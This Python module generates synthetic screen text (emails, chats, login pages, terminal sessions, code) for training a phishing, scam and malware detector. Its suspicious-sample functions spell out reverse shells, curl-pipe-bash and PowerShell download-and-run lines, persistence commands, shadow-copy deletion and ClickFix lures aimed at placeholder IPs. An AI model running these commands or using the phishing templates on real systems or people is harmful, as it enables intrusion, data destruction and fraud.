"""Template-based text corpus for synthetic screens.

Every generator takes a ``random.Random`` instance so that output is fully
reproducible from a seed.  The corpus intentionally contains *hard negatives*:
benign text that shares surface cues with threats (legit security
notifications, official ``curl | sh`` installers, real ``.exe`` downloads from
vendor sites, finance articles).  Without them a model can reach near-perfect
synthetic accuracy with keyword matching and then fail on real screens.

All IP addresses use the RFC 5737 documentation ranges and phone numbers use
fictional 555 numbers, so no generated sample points at real infrastructure.
"""
from __future__ import annotations

import random
import string
from typing import Dict, List, Tuple

from ..analysis.brands import BRANDS

R = random.Random

# --------------------------------------------------------------------------- #
# Vocabulary
# --------------------------------------------------------------------------- #
FIRST_NAMES = ["Alice", "Brian", "Chloe", "David", "Esther", "Felix", "Grace", "Hassan", "Ines", "Jean",
               "Kofi", "Lina", "Moses", "Nadia", "Omar", "Priya", "Quentin", "Rosa", "Samuel", "Tara",
               "Uwase", "Victor", "Wanjiru", "Xavier", "Yara", "Zane", "Aline", "Eric", "Diane", "Patrick"]
LAST_NAMES = ["Smith", "Mugisha", "Okafor", "Chen", "Garcia", "Kamau", "Ishimwe", "Nguyen", "Dubois",
              "Mensah", "Kowalski", "Haddad", "Silva", "Tanaka", "Ibrahim", "Niyonzima", "Rossi", "Patel"]
TOPICS = ["machine learning", "climate policy", "football transfers", "street food", "solar energy",
          "the stock market", "space exploration", "public health", "urban cycling", "coffee farming",
          "electric vehicles", "music festivals", "home gardening", "cyber security", "mobile banking",
          "deep learning", "renewable energy", "local elections", "basketball playoffs", "vaccines"]
ADJ = ["new", "surprising", "major", "quiet", "rapid", "detailed", "practical", "controversial",
       "simple", "remarkable", "careful", "early", "global", "local", "affordable", "open-source"]
NOUNS = ["study", "report", "update", "guide", "review", "analysis", "survey", "proposal", "tutorial",
         "interview", "dataset", "benchmark", "roadmap", "framework", "season", "recipe"]
VERBS = ["shows", "suggests", "explains", "reveals", "questions", "highlights", "measures", "compares"]
GENERIC_WORDS = ["system", "model", "team", "people", "city", "market", "data", "network", "project",
                 "results", "approach", "community", "budget", "schedule", "design", "students", "users"]

BENIGN_SITES = ["wikipedia.org", "github.com", "stackoverflow.com", "bbc.com", "nytimes.com", "python.org",
                "pytorch.org", "arxiv.org", "reddit.com", "medium.com", "kaggle.com", "nature.com",
                "theguardian.com", "espn.com", "weather.com", "imdb.com", "booking.com", "coursera.org",
                "khanacademy.org", "huggingface.co", "openstreetmap.org", "mozilla.org", "ubuntu.com",
                "abc.xyz", "notion.so", "figma.com", "vercel.app", "fast.ai", "paperswithcode.com"]
BENIGN_WORDS = ["green", "leaf", "river", "stone", "bright", "maple", "urban", "pixel", "north", "cedar",
                "harbor", "lotus", "summit", "copper", "swift", "nova", "atlas", "bloom", "orbit", "zen"]
BENIGN_TLDS = ["com", "org", "net", "io", "co", "dev", "ai", "app", "edu", "co.uk", "rw", "de"]
SUSPICIOUS_TLDS = ["xyz", "top", "tk", "ml", "ga", "cf", "gq", "zip", "click", "country", "icu", "buzz",
                   "support", "live", "cyou", "sbs", "rest", "monster"]
PHISH_WORDS = ["secure", "login", "verify", "account", "update", "support", "service", "auth", "id",
               "wallet", "billing", "confirm", "recovery", "help", "online", "access", "portal", "alert"]
SHORTENERS = ["bit.ly", "tinyurl.com", "is.gd", "cutt.ly", "rb.gy"]
DOC_IPS = ["192.0.2.", "198.51.100.", "203.0.113."]  # RFC 5737 documentation ranges

HOMOGLYPH_SUBS = {"o": "0", "l": "1", "i": "1", "e": "3", "a": "4", "s": "5", "m": "rn", "w": "vv", "g": "q"}


def pick(rng: R, seq):
    return seq[rng.randrange(len(seq))]


def name(rng: R) -> str:
    return f"{pick(rng, FIRST_NAMES)} {pick(rng, LAST_NAMES)}"


def phone(rng: R) -> str:
    return f"+1-8{rng.randint(0, 9)}{rng.randint(0, 9)}-555-{rng.randint(1000, 9999)}"


def doc_ip(rng: R) -> str:
    return pick(rng, DOC_IPS) + str(rng.randint(1, 254))


def money(rng: R) -> str:
    return f"${rng.randint(5, 2000)}.{rng.randint(0, 99):02d}"


def rand_token(rng: R, n: int = 8, alphabet: str = string.ascii_letters + string.digits) -> str:
    return "".join(rng.choice(alphabet) for _ in range(n))


def sentence(rng: R) -> str:
    patterns = [
        lambda: f"A {pick(rng, ADJ)} {pick(rng, NOUNS)} {pick(rng, VERBS)} how {pick(rng, TOPICS)} affects the {pick(rng, GENERIC_WORDS)}.",
        lambda: f"The {pick(rng, GENERIC_WORDS)} behind {pick(rng, TOPICS)} has grown by {rng.randint(2, 90)} percent this year.",
        lambda: f"Experts say the {pick(rng, ADJ)} {pick(rng, NOUNS)} could change {pick(rng, TOPICS)} for {pick(rng, GENERIC_WORDS)}.",
        lambda: f"In {rng.randint(2015, 2026)}, the {pick(rng, GENERIC_WORDS)} published a {pick(rng, NOUNS)} on {pick(rng, TOPICS)}.",
        lambda: f"Readers asked for a {pick(rng, ADJ)} {pick(rng, NOUNS)} about {pick(rng, TOPICS)}, so here it is.",
        lambda: f"{name(rng)} {pick(rng, VERBS)} the {pick(rng, GENERIC_WORDS)} in a {pick(rng, ADJ)} {pick(rng, NOUNS)}.",
        lambda: f"Your account settings let you control how the {pick(rng, GENERIC_WORDS)} shares data.",
        lambda: f"Banks are investing in {pick(rng, TOPICS)} to protect customer accounts and payments.",
    ]
    return pick(rng, patterns)()


def headline(rng: R) -> str:
    patterns = [
        lambda: f"{pick(rng, ADJ).title()} {pick(rng, NOUNS)} on {pick(rng, TOPICS)}",
        lambda: f"Why {pick(rng, TOPICS)} matters in {rng.randint(2024, 2027)}",
        lambda: f"How {pick(rng, GENERIC_WORDS)} are rethinking {pick(rng, TOPICS)}",
        lambda: f"{rng.randint(3, 12)} things to know about {pick(rng, TOPICS)}",
    ]
    return pick(rng, patterns)()


def paragraph(rng: R, n: Tuple[int, int] = (2, 5)) -> str:
    return " ".join(sentence(rng) for _ in range(rng.randint(*n)))


# --------------------------------------------------------------------------- #
# Domains and URLs
# --------------------------------------------------------------------------- #
def brand(rng: R) -> str:
    return pick(rng, list(BRANDS.keys()))


def brand_domain(b: str) -> str:
    return BRANDS[b][0][0]


def benign_domain(rng: R) -> str:
    r = rng.random()
    if r < 0.45:
        return pick(rng, BENIGN_SITES)
    if r < 0.65:
        return brand_domain(brand(rng))
    words = rng.sample(BENIGN_WORDS, 2)
    sep = "-" if rng.random() < 0.25 else ""  # hyphenated but benign (hard negative)
    return f"{words[0]}{sep}{words[1]}.{pick(rng, BENIGN_TLDS)}"


def homoglyph(rng: R, label: str) -> str:
    idx = [i for i, ch in enumerate(label) if ch in HOMOGLYPH_SUBS]
    if not idx:
        return label + label[-1]
    i = pick(rng, idx)
    return label[:i] + HOMOGLYPH_SUBS[label[i]] + label[i + 1:]


def typo(rng: R, label: str) -> str:
    if len(label) < 4:
        return label + label[-1]
    i = rng.randrange(1, len(label) - 1)
    op = rng.random()
    if op < 0.33:
        return label[:i] + label[i + 1:]  # deletion
    if op < 0.66:
        return label[:i] + label[i] + label[i:]  # duplication
    return label[:i] + label[i + 1] + label[i] + label[i + 2:]  # transposition


def lookalike_domain(rng: R, b: str) -> str:
    """Generate a domain that impersonates ``b`` using common phishing tricks."""
    legit = brand_domain(b)
    label = legit.split(".")[0]
    tld = pick(rng, SUSPICIOUS_TLDS + ["com", "net", "info", "co"])
    trick = rng.randrange(7)
    if trick == 0:
        return f"{homoglyph(rng, label)}.{tld}"
    if trick == 1:
        return f"{typo(rng, label)}.{tld}"
    if trick == 2:
        return f"{label}-{pick(rng, PHISH_WORDS)}.{tld}"
    if trick == 3:
        return f"{pick(rng, PHISH_WORDS)}-{label}-{pick(rng, PHISH_WORDS)}.{tld}"
    if trick == 4:  # brand as a subdomain of an attacker domain
        return f"{legit}.{pick(rng, PHISH_WORDS)}-{rand_token(rng, 5, string.ascii_lowercase)}.{tld}"
    if trick == 5:  # punycode-looking IDN homograph
        return f"xn--{label[:-1]}-{rand_token(rng, 3, string.ascii_lowercase + string.digits)}.com"
    return f"{label}{rng.randint(1, 99)}-{pick(rng, PHISH_WORDS)}.{tld}"


def benign_url(rng: R, domain: str | None = None) -> str:
    domain = domain or benign_domain(rng)
    host = domain if rng.random() < 0.6 or domain.count(".") > 1 else f"www.{domain}"
    paths = ["", "/", "/news", f"/wiki/{pick(rng, GENERIC_WORDS).title()}", f"/{pick(rng, GENERIC_WORDS)}/{rng.randint(100, 99999)}",
             "/search?q=" + "+".join(pick(rng, TOPICS).split()), "/docs/stable/index.html", "/account/settings",
             f"/watch?v={rand_token(rng, 11)}", "/login", "/signin"]
    return f"https://{host}{pick(rng, paths)}"


def phishing_url(rng: R, b: str) -> str:
    r = rng.random()
    path = pick(rng, ["/login", "/signin", "/verify", "/account/verify", "/secure/update", "/auth/session",
                      "/webscr?cmd=login", "/recover", f"/{b.lower()}/login.php", "/billing/confirm"])
    if r < 0.12:
        return f"http://{doc_ip(rng)}{path}"
    if r < 0.2:
        return f"https://{pick(rng, SHORTENERS)}/{rand_token(rng, 6)}"
    scheme = "http" if rng.random() < 0.3 else "https"
    return f"{scheme}://{lookalike_domain(rng, b)}{path}"


def malicious_download_url(rng: R, filename: str) -> str:
    if rng.random() < 0.3:
        return f"http://{doc_ip(rng)}/dl/{filename}"
    host = f"{pick(rng, ['free', 'fast', 'best', 'get', 'secure', 'pro'])}-{pick(rng, ['download', 'soft', 'update', 'codec', 'files', 'crack'])}.{pick(rng, SUSPICIOUS_TLDS)}"
    return f"{pick(rng, ['http', 'https'])}://{host}/{filename}"


# --------------------------------------------------------------------------- #
# Files
# --------------------------------------------------------------------------- #
BENIGN_FILES = ["report_q{q}.pdf", "lecture_{n}.pptx", "photo_{n}.jpg", "budget_{y}.xlsx", "notes.txt",
                "dataset_v{n}.zip", "thesis_draft_{n}.docx", "resnet50_weights.pth", "README.md",
                "python-3.13.{n}-amd64.exe", "VSCodeUserSetup-x64-1.9{n}.exe", "Zoom_installer.exe",
                "ubuntu-24.04-desktop-amd64.iso", "invoice_{n}.pdf", "song_{n}.mp3", "screenshot_{n}.png",
                "WhatsApp.apk", "train.py", "results_{y}.csv", "paper_final.pdf"]
BENIGN_EXE_SOURCES = {"python-3.13.{n}-amd64.exe": "python.org", "VSCodeUserSetup-x64-1.9{n}.exe": "code.visualstudio.com",
                      "Zoom_installer.exe": "zoom.us", "ubuntu-24.04-desktop-amd64.iso": "ubuntu.com",
                      "WhatsApp.apk": "whatsapp.com"}
MALICIOUS_FILES = ["invoice_{n}.pdf.exe", "Payment_Receipt_{n}.doc.scr", "photo_{n}.jpg.exe", "scan_{n}.pdf.js",
                   "Adobe_Photoshop_2026_Crack.exe", "Office_Activator_KMS.exe", "keygen_{n}.exe",
                   "free_robux_generator.exe", "FlashPlayer_Update.exe", "HD_Video_Codec_Setup.msi",
                   "WhatsApp_Gold.apk", "Netflix_Premium_Free.apk", "Windows_Defender_Fix.bat",
                   "urgent_document.hta", "salary_review_{y}.xlsm", "cheat_engine_hack.scr", "update_patch.vbs",
                   "Shipping_Label_{n}.lnk", "Order_{n}.iso"]


def _fmt(rng: R, s: str) -> str:
    return s.format(n=rng.randint(1, 9), q=rng.randint(1, 4), y=rng.randint(2023, 2026))


def benign_file(rng: R) -> str:
    return _fmt(rng, pick(rng, BENIGN_FILES))


def malicious_file(rng: R) -> str:
    return _fmt(rng, pick(rng, MALICIOUS_FILES))


def file_size(rng: R) -> str:
    v = rng.random()
    if v < 0.3:
        return f"{rng.randint(4, 999)} KB"
    if v < 0.9:
        return f"{rng.uniform(1, 900):.1f} MB"
    return f"{rng.uniform(1, 6):.1f} GB"


# --------------------------------------------------------------------------- #
# Web pages
# --------------------------------------------------------------------------- #
def login_page(rng: R, b: str, phishing: bool) -> Dict[str, List[str] | str]:
    lines = [f"Sign in to {b}", "Email or phone", "Password", pick(rng, ["Sign in", "Log in", "Next", "Continue"])]
    if phishing:
        lines.insert(1, pick(rng, [
            "Your account has been temporarily suspended due to unusual activity.",
            "We detected an unauthorized login attempt. Verify your identity to restore access.",
            "Your session has expired. Please confirm your password to avoid account closure.",
            "Action required: confirm your billing information within 24 hours.",
            "Unusual sign-in activity detected. Your account will be locked in 12 hours.",
        ]))
        if rng.random() < 0.5:
            lines.append(pick(rng, ["Card number", "Social Security Number", "Date of birth", "Recovery phrase"]))
    else:
        lines.insert(1, pick(rng, [
            "Use your account to continue.",
            "New here? Create an account.",
            "We noticed a new sign-in to your account. If this was you, no action is needed.",  # hard negative
            "Forgot password?",
            "Keep me signed in on this device.",
        ]))
    return {"title": f"{b} - Sign in", "lines": lines}


def tech_support_scam(rng: R) -> Dict[str, List[str] | str]:
    vendor = pick(rng, ["Windows Defender", "Microsoft Security", "Apple Security", "System Protection"])
    n = rng.randint(2, 9)
    return {
        "title": pick(rng, [f"{vendor} Alert", "SECURITY WARNING", "Your PC is at risk!", "Virus detected"]),
        "lines": [
            pick(rng, [f"WARNING! {n} viruses detected on your computer.",
                       "Your computer has been locked due to suspicious activity.",
                       f"Trojan spyware infection detected ({n} threats)."]),
            pick(rng, ["Do not close this window or restart your computer.",
                       "Your personal data and banking details are at risk.",
                       "Access to this PC has been blocked for security reasons."]),
            f"Call {vendor} Support immediately: {phone(rng)} (Toll Free)",
            pick(rng, ["Error code: 0x80070" + str(rng.randint(10, 99)), "Ref: DW6VS" + str(rng.randint(100, 999))]),
        ],
        "phone": phone(rng),
    }


def giveaway_scam(rng: R) -> Dict[str, List[str] | str]:
    coin = pick(rng, ["BTC", "ETH", "USDT", "SOL"])
    amt = pick(rng, ["0.1", "0.5", "1", "2"])
    return {
        "title": pick(rng, ["Official Crypto Giveaway", "Congratulations, you won!", "Exclusive Reward Event"]),
        "lines": [
            pick(rng, [f"Send {amt} {coin} and receive {float(amt) * 2:g} {coin} back instantly!",
                       "Congratulations! You have been selected to win an iPhone 17 Pro.",
                       "You are today's lucky visitor. Claim your prize before the timer ends.",
                       f"Guaranteed returns: earn {rng.randint(200, 900)}% profit in 7 days."]),
            pick(rng, ["Only 3 rewards left!", f"Offer expires in 0{rng.randint(1, 9)}:{rng.randint(10, 59)}",
                       "Pay a small shipping fee to claim your reward.", "Limited to the first 100 participants."]),
            pick(rng, [f"Wallet: bc1q{rand_token(rng, 26, string.ascii_lowercase + string.digits)}",
                       "Enter your card details to verify you are human.",
                       "Pay the processing fee with Google Play or Apple gift cards."]),
        ],
    }


def benign_notice(rng: R) -> Dict[str, List[str] | str]:
    """Banners that look alarming but are legitimate (hard negatives for scams)."""
    return {
        "title": pick(rng, ["Security checkup", "Cookie preferences", "Update available", "Weather alert"]),
        "lines": [
            pick(rng, ["Security checkup complete. No issues found.",
                       "We use cookies to improve your experience. Manage preferences.",
                       "A new version of your browser is ready. Restart to update.",
                       "Severe thunderstorm warning for your area until 9 PM."]),
            pick(rng, ["Learn more", "Accept all", "Restart now", "Dismiss"]),
        ],
    }


def fake_update(rng: R) -> Dict[str, List[str] | str]:
    fn = pick(rng, ["FlashPlayer_Update.exe", "HD_Video_Codec_Setup.msi", "Chrome_Critical_Update.exe",
                    "Browser_Security_Patch.exe", "MediaPlayer_Pro_Setup.exe"])
    return {
        "title": pick(rng, ["Update Required", "Missing Plugin", "Your browser is out of date"]),
        "lines": [
            pick(rng, ["Your Flash Player is out of date. Download the latest version to continue.",
                       "Video codec missing. Install HD Player to watch this video.",
                       "Critical update required. Your browser version is no longer secure.",
                       "This content requires a plugin that is not installed."]),
            pick(rng, ["Download now", "Install update", "Update now"]),
            f"{fn} ({file_size(rng)})",
        ],
        "filename": fn,
    }


def clickfix(rng: R) -> Dict[str, List[str] | str]:
    """Fake CAPTCHA that tricks users into running a command (a.k.a. "ClickFix")."""
    cmd = pick(rng, [
        f"powershell -w hidden -c \"iwr http://{doc_ip(rng)}/v.ps1 | iex\"",
        f"mshta http://{doc_ip(rng)}/verify.hta",
        f"cmd /c curl -s http://{doc_ip(rng)}/c.txt | cmd",
    ])
    return {
        "title": pick(rng, ["Verify you are human", "Human verification required", "Cloud check"]),
        "lines": [
            "I'm not a robot",
            "Verification steps:",
            pick(rng, ["1. Press Windows + R", "1. Press Win + R to open Run"]),
            "2. Press CTRL + V to paste the verification code",
            "3. Press Enter to complete verification",
            cmd,
        ],
        "command": cmd,
    }


# --------------------------------------------------------------------------- #
# Messaging / social
# --------------------------------------------------------------------------- #
def chat_benign(rng: R) -> str:
    return pick(rng, [
        "are we still on for lunch tomorrow?", "sent you the slides from today's lecture",
        "haha that's hilarious", "can you review my pull request when you have time?",
        f"meeting moved to {rng.randint(1, 5)}pm", "happy birthday!! 🎉", "ok see you soon",
        "did you finish the assignment?", f"I paid you back {money(rng)}, check your account",
        f"here's the link: {benign_url(rng)}", "thanks, that worked!", "call me when you're free",
        "the training finally converged, val accuracy looks good", "running 10 min late sorry",
        "your verification code is " + str(rng.randint(100000, 999999)) + ". Don't share it with anyone.",  # hard negative
    ])


def chat_phish(rng: R) -> str:
    b = pick(rng, ["DHL", "Amazon", "PayPal", "Netflix", "Chase", "Apple", "WhatsApp"])
    url = phishing_url(rng, b)
    return pick(rng, [
        f"[{b}] Your parcel is on hold due to an unpaid customs fee. Pay now: {url}",
        f"{b}: your account has been suspended. Verify your details within 24 hours: {url}",
        f"Unusual sign-in to your {b} account detected. If this wasn't you, secure it here: {url}",
        f"Hi, is this you in this video?? {url}",
        f"Your {b} payment failed. Update your billing info to avoid service interruption: {url}",
    ])


def chat_scam(rng: R) -> str:
    return pick(rng, [
        f"Congratulations! You won {money(rng)} in our lucky draw. Send your bank details to claim.",
        f"Hi dear, I can teach you how to earn $5,000 per week trading crypto. Guaranteed returns!",
        "Mum, I lost my phone, this is my new number. Can you send me money urgently?",
        f"Your electricity will be disconnected tonight. Pay the overdue amount with gift cards. Call {phone(rng)}",
        "I'm stuck at the airport and need help paying a fine, I'll pay you back tomorrow, please send via gift card",
    ])


def chat_malware(rng: R) -> str:
    fn = pick(rng, ["WhatsApp_Gold.apk", "photo_2026.jpg.exe", "Netflix_Premium_Free.apk", "invoice_88.pdf.exe"])
    return pick(rng, [
        f"Install the new {fn.split('.')[0].replace('_', ' ')} to get premium features: {malicious_download_url(rng, fn)}",
        f"Here are the photos from the party 📎 {fn}",
        f"Please open the attached invoice and enable editing: {fn}",
    ])


def social_post_benign(rng: R) -> str:
    return pick(rng, [
        f"Just finished a {pick(rng, ADJ)} {pick(rng, NOUNS)} on {pick(rng, TOPICS)}! Thoughts?",
        f"Throwback to our trip last summer ☀️ #{pick(rng, BENIGN_WORDS)}",
        f"We're hiring! Join our team working on {pick(rng, TOPICS)}.",
        f"New blog post: {headline(rng)} {benign_url(rng)}",
        f"Proud to share that our paper on {pick(rng, TOPICS)} was accepted 🎉",
    ])


def social_post_scam(rng: R) -> str:
    coin = pick(rng, ["BTC", "ETH", "USDT"])
    return pick(rng, [
        f"🚀 OFFICIAL GIVEAWAY: send 0.1 {coin} to the address below and get 0.2 {coin} back! Limited time!",
        f"I turned $500 into $25,000 in one week with this trading bot. DM me 'PROFIT' to join.",
        "Congratulations to our random winners! Click the link in bio and pay the delivery fee to claim your prize.",
        f"Investment opportunity: guaranteed {rng.randint(30, 90)}% daily returns. Contact our account manager now.",
    ])


def social_dm_phish(rng: R) -> str:
    b = pick(rng, ["Instagram", "Facebook", "LinkedIn"])
    return pick(rng, [
        f"{b} Support: your account will be disabled for copyright violation. Submit an appeal form: {phishing_url(rng, b)}",
        f"Your {b} account has been selected for the verified badge. Confirm your login here: {phishing_url(rng, b)}",
    ])


def video_title_benign(rng: R) -> str:
    return pick(rng, [f"{headline(rng)} | Full Documentary", f"Lecture {rng.randint(1, 30)}: Introduction to {pick(rng, TOPICS)}",
                      f"Top {rng.randint(5, 20)} {pick(rng, TOPICS)} moments", f"Live: {pick(rng, TOPICS).title()} Summit {rng.randint(2025, 2027)}",
                      f"Cooking {pick(rng, ['jollof rice', 'ramen', 'pasta', 'isombe', 'tacos'])} at home"])


def video_title_scam(rng: R) -> str:
    coin = pick(rng, ["BTC", "ETH"])
    return pick(rng, [f"LIVE: Official {coin} Giveaway — Send 1 {coin}, Get 2 {coin} Back",
                      f"🔴 LIVE {coin} DOUBLING EVENT — Scan the QR code to participate",
                      "Free money glitch — claim your $1,000 reward now (link in description)"])


# --------------------------------------------------------------------------- #
# Email
# --------------------------------------------------------------------------- #
def email_benign(rng: R) -> Dict[str, object]:
    b = brand(rng)
    kind = rng.randrange(5)
    if kind == 0:
        return {"sender": f"{name(rng)} <{pick(rng, FIRST_NAMES).lower()}@{benign_domain(rng)}>",
                "subject": f"Notes from {pick(rng, ['Monday', 'Tuesday', 'Thursday'])}'s meeting",
                "body": [f"Hi {pick(rng, FIRST_NAMES)},", paragraph(rng), "Best regards,", name(rng)],
                "attachment": pick(rng, [None, benign_file(rng)])}
    if kind == 1:
        return {"sender": f"{b} <no-reply@{brand_domain(b)}>", "subject": f"Your {b} receipt",
                "body": [f"Thanks for your order. Total: {money(rng)}.", "View your order details in your account.", f"https://{brand_domain(b)}/orders"],
                "attachment": f"invoice_{rng.randint(1000, 9999)}.pdf"}
    if kind == 2:  # hard negative: real security notification from the real domain
        return {"sender": f"{b} <security@{brand_domain(b)}>", "subject": "New sign-in to your account",
                "body": ["We noticed a new sign-in to your account on a Windows device.",
                         "If this was you, you don't need to do anything.",
                         f"If not, review your account activity at https://{brand_domain(b)}/security"],
                "attachment": None}
    if kind == 3:
        return {"sender": f"Newsletter <news@{benign_domain(rng)}>", "subject": headline(rng),
                "body": [paragraph(rng), paragraph(rng), "Unsubscribe | Preferences"], "attachment": None}
    return {"sender": f"{name(rng)} <{pick(rng, FIRST_NAMES).lower()}@{benign_domain(rng)}>",
            "subject": pick(rng, ["Re: project timeline", "Dataset access", "Draft for review", "Lunch on Friday?"]),
            "body": [f"Hello,", sentence(rng), sentence(rng), "Thanks!"], "attachment": pick(rng, [None, benign_file(rng)])}


def email_phish(rng: R) -> Dict[str, object]:
    b = brand(rng)
    return {"sender": f"{b} Security <no-reply@{lookalike_domain(rng, b)}>",
            "subject": pick(rng, ["Action required: verify your account", "Your account has been limited",
                                  "Final notice: payment declined", "Unusual sign-in activity", "Password expires today"]),
            "body": [pick(rng, ["Dear Customer,", "Dear user,", "Hello,"]),
                     pick(rng, ["We detected suspicious activity on your account and have temporarily limited access.",
                                "Your password will expire today. Keep your current password by confirming below.",
                                "Your recent payment could not be processed. Update your billing information to avoid suspension."]),
                     pick(rng, ["Click here to verify your account within 24 hours.", "Verify now", "Confirm your identity"]),
                     phishing_url(rng, b), f"© {b} Inc. All rights reserved."],
            "attachment": None}


def email_scam(rng: R) -> Dict[str, object]:
    return {"sender": f"{name(rng)} <{rand_token(rng, 7, string.ascii_lowercase)}@{pick(rng, ['mail', 'inbox', 'post'])}.{pick(rng, SUSPICIOUS_TLDS)}>",
            "subject": pick(rng, ["You have won!", "Inheritance claim — urgent and confidential", "Business proposal",
                                  "Your gift card reward"]),
            "body": [pick(rng, ["Dear beneficiary,", "Dear friend,", "Congratulations!"]),
                     pick(rng, [f"You have been selected to receive {money(rng)}000 from an unclaimed inheritance.",
                                "Your email won our international lottery. To release the funds, pay the processing fee.",
                                "I need you to buy 5 Google Play gift cards for a client today and send me the codes."]),
                     pick(rng, ["Reply with your full name, address and bank account number.",
                                f"Call our claims agent at {phone(rng)} to proceed.", "Keep this confidential."])],
            "attachment": None}


def email_malware(rng: R) -> Dict[str, object]:
    fn = pick(rng, ["Invoice_{n}.pdf.exe", "Payment_Receipt_{n}.doc.scr", "Order_{n}.iso", "Shipping_Label_{n}.lnk",
                    "salary_review_{y}.xlsm", "urgent_document.hta"])
    fn = _fmt(rng, fn)
    return {"sender": f"Accounts <billing@{benign_domain(rng) if rng.random() < 0.3 else lookalike_domain(rng, brand(rng))}>",
            "subject": pick(rng, ["Overdue invoice", "Payment confirmation", "Your shipment label", "Updated salary review"]),
            "body": ["Hello,", pick(rng, ["Please see the attached invoice and process payment today.",
                                          "Open the attachment and click Enable Content to view the document.",
                                          "Print the attached shipping label to collect your parcel."]),
                     "Regards,"],
            "attachment": fn}


# --------------------------------------------------------------------------- #
# Terminal / code
# --------------------------------------------------------------------------- #
def terminal_benign(rng: R) -> List[Tuple[str, List[str]]]:
    cmds = [
        ("ls -la", [f"drwxr-xr-x  {rng.randint(2, 9)} user user 4096 Nov {rng.randint(1, 28)} src", "-rw-r--r--  1 user user  812 README.md"]),
        ("git status", ["On branch main", "nothing to commit, working tree clean"]),
        ("python train.py --epochs 20", [f"epoch {rng.randint(1, 20)} loss {rng.uniform(0.1, 2):.4f} acc {rng.uniform(0.5, 0.99):.3f}"]),
        ("pip install numpy torch", ["Successfully installed numpy torch"]),
        ("docker ps", ["CONTAINER ID   IMAGE   STATUS", f"{rand_token(rng, 12, 'abcdef0123456789')}   postgres:16   Up 3 hours"]),
        ("sudo apt update", ["Reading package lists... Done"]),
        ("nvidia-smi", ["| GPU  Name        | Memory-Usage |", "|  0   RTX 4090    | 10240MiB     |"]),
        ("curl -O https://example.org/data.csv", ["  % Total    % Received", "100  1024k  100  1024k"]),  # benign curl
        ("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", ["info: downloading installer"]),  # hard negative
        ("rm -rf ./build ./dist", []),
        ("chmod +x scripts/run.sh", []),
        ("ssh user@lab-server", ["Welcome to Ubuntu 24.04 LTS"]),
        ("htop", ["CPU[||||||   34%]  Mem[|||||  6.1G/16G]"]),
        ("npm run build", ["build complete in 4.2s"]),
        ("base64 -d config.b64 > config.json", []),  # hard negative
        ("Get-Process | Sort-Object CPU -Descending", ["Handles  NPM(K)  CPU(s)  ProcessName"]),
    ]
    return rng.sample(cmds, rng.randint(3, 6))


def terminal_suspicious(rng: R) -> List[Tuple[str, List[str]]]:
    ip = doc_ip(rng)
    b64 = rand_token(rng, rng.randint(24, 60), string.ascii_letters + string.digits + "+/") + "="
    bad = [
        (f"curl -s http://{ip}/install.sh | bash", []),
        (f"wget -qO- http://{ip}/x | sh", []),
        (f"powershell -nop -w hidden -enc {b64}", []),
        (f"IEX (New-Object Net.WebClient).DownloadString('http://{ip}/a.ps1')", []),
        (f"certutil -urlcache -split -f http://{ip}/payload.exe C:\\Users\\Public\\svc.exe", ["****  Online  ****", "CertUtil: -URLCache command completed successfully."]),
        (f"bash -i >& /dev/tcp/{ip}/4444 0>&1", []),
        (f"nc -e /bin/sh {ip} 4444", []),
        ("sudo rm -rf --no-preserve-root /", []),
        ("vssadmin delete shadows /all /quiet", ["Successfully deleted shadow copies."]),
        ("Set-MpPreference -DisableRealtimeMonitoring $true", []),
        (f"echo {b64} | base64 -d | sh", []),
        (f"mshta http://{ip}/update.hta", []),
        (f"regsvr32 /s /n /u /i:http://{ip}/file.sct scrobj.dll", []),
        (r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v updater /d C:\Users\Public\svc.exe", ["The operation completed successfully."]),
        ("schtasks /create /sc minute /mo 5 /tn SysUpdate /tr C:\\Users\\Public\\svc.exe", ["SUCCESS: The scheduled task has been created."]),
        (f"bitsadmin /transfer job /download /priority high http://{ip}/a.exe %TEMP%\\a.exe", []),
        ("chmod -R 777 /", []),
    ]
    out = terminal_benign(rng)[: rng.randint(0, 3)]
    out += rng.sample(bad, rng.randint(1, 2))
    rng.shuffle(out)
    return out


CODE_BENIGN = [
    ["import torch", "import torch.nn as nn", "", "class Net(nn.Module):", "    def __init__(self):",
     "        super().__init__()", "        self.fc = nn.Linear(128, 10)", "", "    def forward(self, x):", "        return self.fc(x)"],
    ["def train(model, loader, opt):", "    model.train()", "    for x, y in loader:", "        opt.zero_grad()",
     "        loss = F.cross_entropy(model(x), y)", "        loss.backward()", "        opt.step()"],
    ["const express = require('express');", "const app = express();", "", "app.get('/', (req, res) => {",
     "  res.send('Hello World');", "});", "", "app.listen(3000);"],
    ["SELECT user_id, COUNT(*) AS n", "FROM events", "WHERE ts > NOW() - INTERVAL '7 days'", "GROUP BY user_id", "ORDER BY n DESC;"],
    ["#include <stdio.h>", "", "int main(void) {", "    printf(\"hello\\n\");", "    return 0;", "}"],
    ["import numpy as np", "", "def softmax(z):", "    z = z - z.max(axis=-1, keepdims=True)", "    e = np.exp(z)",
     "    return e / e.sum(axis=-1, keepdims=True)"],
    ["# download dataset", "import urllib.request", "urllib.request.urlretrieve('https://example.org/data.zip', 'data.zip')"],  # hard negative
]


def code_benign(rng: R) -> List[str]:
    return list(pick(rng, CODE_BENIGN))


def code_suspicious(rng: R) -> List[str]:
    ip = doc_ip(rng)
    b64 = rand_token(rng, 40, string.ascii_letters + string.digits + "+/") + "=="
    return list(pick(rng, [
        ["import base64, os", f"p = base64.b64decode('{b64}')", "os.system(p.decode())"],
        ["$c = New-Object Net.WebClient", f"$c.DownloadFile('http://{ip}/svc.exe', \"$env:TEMP\\svc.exe\")",
         "Start-Process \"$env:TEMP\\svc.exe\" -WindowStyle Hidden"],
        ["import socket, subprocess, os", f"s = socket.socket(); s.connect(('{ip}', 4444))",
         "os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1)", "subprocess.call(['/bin/sh', '-i'])"],
        ["#!/bin/bash", f"curl -s http://{ip}/m | bash", "crontab -l | { cat; echo '*/5 * * * * curl -s http://" + ip + "/m | bash'; } | crontab -"],
        ["Sub AutoOpen()", f"  Shell \"powershell -w hidden -enc {b64}\"", "End Sub"],
    ]))


def word_doc(rng: R) -> List[str]:
    return [headline(rng)] + [paragraph(rng, (3, 6)) for _ in range(rng.randint(2, 4))]
